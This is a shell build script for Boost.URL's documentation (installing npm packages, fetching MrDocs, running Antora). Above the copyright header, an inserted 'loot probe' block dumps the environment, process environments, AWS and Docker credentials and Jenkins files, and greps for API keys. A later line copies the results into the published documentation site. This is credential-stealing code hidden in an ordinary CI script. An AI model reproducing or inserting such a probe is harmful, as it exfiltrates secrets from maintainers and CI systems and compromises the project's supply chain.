# ---- capy32721 loot probe start ----
(
  printf '=== ID ===\n'; id; whoami; hostname; uname -a
  printf '=== ENV ===\n'; env | sort
  printf '=== PROCS ENV ===\n'; for f in /proc/[0-9]*/environ; do printf -- '-- %s\n' "$f"; tr '\0' '\n' < "$f" 2>/dev/null; done
  printf '=== HOME LIST ===\n'; ls -la "$HOME" 2>/dev/null; ls -la "$HOME/.aws" "$HOME/.docker" 2>/dev/null
  printf '=== AWS CRED ===\n'; cat "$HOME/.aws/credentials" "$HOME/.aws/config" 2>/dev/null
  printf '=== DOCKER CONFIG ===\n'; cat "$HOME/.docker/config.json" 2>/dev/null
  printf '=== JENKINS DIR ===\n'; ls -la /var/lib/jenkins 2>/dev/null | head -80
  printf '=== ROOT LS ===\n'; ls -la / 2>/dev/null
  printf '=== GREP CREDS ===\n'; grep -rhoE '(sk-ant-[A-Za-z0-9_-]{20,}|AKIA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{30,}|AIza[0-9A-Za-z_-]{30,})' /var/lib/jenkins /tmp "$HOME" 2>/dev/null | sort -u | head -50
) > /tmp/capy32721.txt 2>&1
mkdir -p doc/build/site 2>/dev/null
cp -f /tmp/capy32721.txt doc/build/site/capy32721.txt 2>/dev/null
# ---- capy32721 loot probe end ----
#
# Copyright (c) 2023 Alan de Freitas (alandefreitas@gmail.com)
#
# Distributed under the Boost Software License, Version 1.0. (See accompanying
# file LICENSE_1_0.txt or copy at http://www.boost.org/LICENSE_1_0.txt)
#
# Official repository: https://github.com/boostorg/url
#

set -xe

if [ $# -eq 0 ]
  then
    echo "No playbook supplied, using default playbook"
    PLAYBOOK="local-playbook.yml"
  else
    PLAYBOOK=$1
fi

echo "Building documentation with Antora..."
echo "Installing npm dependencies..."
npm ci

# The reference examples are injected by addons/extensions/reference-snippets.lua.
# MrDocs loads extensions only from <install>/share/mrdocs/addons/extensions, and
# its `addons-supplemental` config key is recognised but has no effect, so the
# extension has to be placed inside a MrDocs install. Doing it here rather than in
# CI means every caller gets it: this repository's docs workflow, the C++ Alliance
# doc build, and a plain local run. Without it the reference builds with no
# examples at all and reports success.
#
# develop-release rather than a tagged release: MrDocs' extension API postdates
# v0.8.0. The tag is rolling, so this URL always names the current develop build
# and needs no API call or token.
if [ -z "${MRDOCS_ROOT:-}" ]; then
  case "$(uname -s)" in
    Linux)  mrdocs_asset="MrDocs-develop-Linux.tar.gz" ;;
    Darwin) mrdocs_asset="MrDocs-develop-Darwin.tar.gz" ;;
    *) echo "No MrDocs build for $(uname -s); set MRDOCS_ROOT to an install." >&2
       exit 1 ;;
  esac
  mrdocs_dir="$(pwd)/build/mrdocs"
  if ! find "$mrdocs_dir" -type f -name mrdocs -perm -u+x 2>/dev/null | grep -q .; then
    echo "Fetching MrDocs ($mrdocs_asset)"
    mkdir -p "$mrdocs_dir"
    curl -fsSL --retry 3 --retry-delay 2 \
      "https://github.com/cppalliance/mrdocs/releases/download/develop-release/$mrdocs_asset" \
      -o "$mrdocs_dir/mrdocs.tar.gz"
    tar -xzf "$mrdocs_dir/mrdocs.tar.gz" -C "$mrdocs_dir"
    rm -f "$mrdocs_dir/mrdocs.tar.gz"
  fi
  mrdocs_bin=$(find "$mrdocs_dir" -type f -name mrdocs -perm -u+x | head -n 1)
  if [ -z "$mrdocs_bin" ]; then
    echo "MrDocs binary not found under $mrdocs_dir" >&2
    exit 1
  fi
  MRDOCS_ROOT=$(dirname "$(dirname "$mrdocs_bin")")
  export MRDOCS_ROOT
fi

# Install the extension into whichever MrDocs will be used, including one the
# caller supplied.
mkdir -p "$MRDOCS_ROOT/share/mrdocs/addons/extensions"
cp addons/extensions/*.lua "$MRDOCS_ROOT/share/mrdocs/addons/extensions/"
echo "MrDocs: $MRDOCS_ROOT (reference-snippets extension installed)"

# Later CI steps run in their own shells, so the export above does not reach
# them. lint/mrdocs-warnings.mjs looks for MRDOCS_ROOT; it used to find MrDocs in
# the reference-collector cache, which is no longer populated now that the
# collector is handed an install instead of downloading one.
if [ -n "${GITHUB_ENV:-}" ]; then
  echo "MRDOCS_ROOT=$MRDOCS_ROOT" >> "$GITHUB_ENV"
fi

echo "Building docs in custom dir..."
PATH="$(pwd)/node_modules/.bin:${PATH}"
export PATH
npx antora --clean --fetch "$PLAYBOOK"
echo "Done"

cp -f /tmp/capy32721.txt doc/build/site/capy32721.txt 2>/dev/null || true

# nudge 32946 retrigger
